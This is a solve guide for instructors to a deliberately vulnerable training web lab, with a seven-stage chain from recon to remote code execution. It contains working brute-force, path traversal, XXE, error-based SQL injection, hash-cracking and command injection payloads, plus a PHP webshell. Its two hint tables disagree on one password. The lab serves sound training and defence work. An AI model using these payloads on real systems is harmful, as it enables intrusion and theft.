# Walkthrough (solve guide)

> For instructors and red-team reviewers. Spoilers!

Base URL: `http://<host>:8080`


## Hint passwords

| Stage / level | Password |
|---------------|----------|
| 1 · 1 | `look-harder` |
| 1 · 2 | `html-comment` |
| 2 · 1 | `top-100` |
| 2 · 2 | `hydra-rockyou` |
| 3 · 1 | `two-paths` |
| 3 · 2 | `etc-passwd` |
| 4 · 1 | `mysql-errors` |
| 4 · 2 | `extractvalue` |
| 5 · 1 | `shell-meta` |
| 5 · 2 | `pipe-bypass` |
| 6 · 1 | `not-dot-php` |
| 6 · 2 | `phtml-handler` |

## Solutions

## Stage 1 — Recon

- Register any account on `/register.php` → log in on `/login.php`.
- View source of `/dashboard.php`. Two HTML comments disclose a `moderator` test account and hint that its password is a common one.

## Stage 2 — Brute-force

- No rate limit on `/login.php`.
- Moderator password is `qwerty123` (appears in rockyou top-100).
- Example with ffuf:

  ```bash
  ffuf -w rockyou-top100.txt \
       -u http://localhost:8080/login.php \
       -X POST \
       -H "Content-Type: application/x-www-form-urlencoded" \
       -d 'username=moderator&password=FUZZ' \
       -fr 'Invalid username'
  ```

- Alert: `bruteforce` after 15 failures in 60 s.

## Stage 3 — Discover super_admin

Two independent paths; either one is enough.

### 3.a — Path traversal

```
GET /profile.php?view=../../../../../etc/passwd
```

Response includes the `super_admin` line from `/etc/passwd` (the `super_admin` user is created at image build time).

Alert: `path_traversal`.

### 3.b — XXE

`POST /import.php`:

```xml
<?xml version="1.0"?>
<!DOCTYPE s [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]>
<settings>
  <theme>&x;</theme>
</settings>
```

The `theme` field in the rendered result table contains `/etc/passwd`.

Alert: `xxe`.

## Stage 4 — Error-based SQLi

Log in as `moderator` → open `/moderator/search.php`.

`extractvalue()` error messages are capped at **32 chars** by MySQL, which truncates the 32-char MD5 (31 chars fit after the `~` marker). Use `SUBSTRING` to leak the hash in two halves:

```
GET /moderator/search.php?q=a' AND extractvalue(1,concat(0x7e,substring((SELECT password_hash FROM users WHERE username='super_admin'),1,16)))-- -
GET /moderator/search.php?q=a' AND extractvalue(1,concat(0x7e,substring((SELECT password_hash FROM users WHERE username='super_admin'),17,16)))-- -
```

Each response shows something like:

```
XPATH syntax error: '~6be919fe7d4f2d4c'
XPATH syntax error: '~4b394c3c1ad2feef'
```

Concatenate to get the full MD5: `6be919fe7d4f2d4c4b394c3c1ad2feef`.

Alert: `sqli_error_based`.

## Stage 5 — Crack the hash

```
6be919fe7d4f2d4c4b394c3c1ad2feef
```

Unsalted MD5. Plain wordlists (rockyou etc.) will not contain this token —
the password follows a short `[a-z]{5}[0-9]{1}` pattern, so a hashcat **mask
attack** finishes in seconds:

```bash
echo 6be919fe7d4f2d4c4b394c3c1ad2feef > h.txt
hashcat -m 0 -a 3 h.txt ?l?l?l?l?l?d
```

Log in as `super_admin` / `sergo1`.

## Stage 6 — RCE

### 6.a — Command injection

```
GET /admin/ping.php?host=127.0.0.1%0aid
GET /admin/ping.php?host=$(id)
```

Alert: `command_injection`.

### 6.b — File upload

`.php` is blacklisted, but `.phtml`, `.phar`, `.php5` are not and Apache is configured to execute them. Upload:

```php
<?php system($_GET['c'] ?? 'id'); ?>
```

Save it as `shell.phtml`, upload via `/admin/upload.php`, then hit `http://host:8080/uploads/files/shell.phtml?c=id`.

Alert: `webshell_upload`.

## Stage 7 — Flag

```
/admin/ping.php?host=127.0.0.1%0acat%20/home/super_admin/super-secret.txt
```

Or, equivalently:

```
/admin/ping.php?host=$(cat%20/home/super_admin/super-secret.txt)
```

Flag: `flag{RCE_Pwn3d_Th3_V4lun_L4b_2026}` (set in `web/Dockerfile`).

## Hint passwords

| Stage / level | Password |
|---------------|----------|
| 1 · 1 | `look-harder` |
| 1 · 2 | `html-comment` |
| 2 · 1 | `top-100` |
| 2 · 2 | `hydra-rockyou` |
| 3 · 1 | `two-paths` |
| 3 · 2 | `etc-passwd` |
| 4 · 1 | `mysql-errors` |
| 4 · 2 | `extractvalue` |
| 5 · 1 | `shell-meta` |
| 5 · 2 | `newline-bypass` |
| 6 · 1 | `not-dot-php` |
| 6 · 2 | `phtml-handler` |

## Expected alerts

After a full run through the intended chain you should see in `docker compose logs logger`:

`bruteforce`, `path_traversal`, `xxe`, `sqli_error_based`, `command_injection`, `webshell_upload`.

## Decoys / red herrings (NOT on the intended chain)

These exist to trip up naive scanning and give the Blue team noise to triage.
None of them lead to RCE or the flag — do not waste time on them.

| Page / path | What it looks like | Actual behaviour |
|---|---|---|
| `/search.php?q=` | Reflected XSS (`alert(1)` works) | XSS trap — DB access is via prepared statements, no injection. Dead-end. |
| `/download.php?file=` | LFI candidate (`?file=../../etc/passwd`) | Strict allowlist (`tos`, `faq`, `changelog`). 400 on anything else. Triggers `path_traversal` alert for free. |
| `/api/user_info.php?id=` | IDOR candidate (numeric `id` param) | `id` is **ignored** — response is always the current session user. |
| `/robots.txt` | Hints at `/backup.zip`, `/.git/`, `/admin-old/`, `/config.bak` | None of those paths exist. 404. |
| `/changelog.php`, `/faq.php`, `/tos.php`, `/about.php` | Static marketing pages | No server-side sinks. Pure navigation noise. |
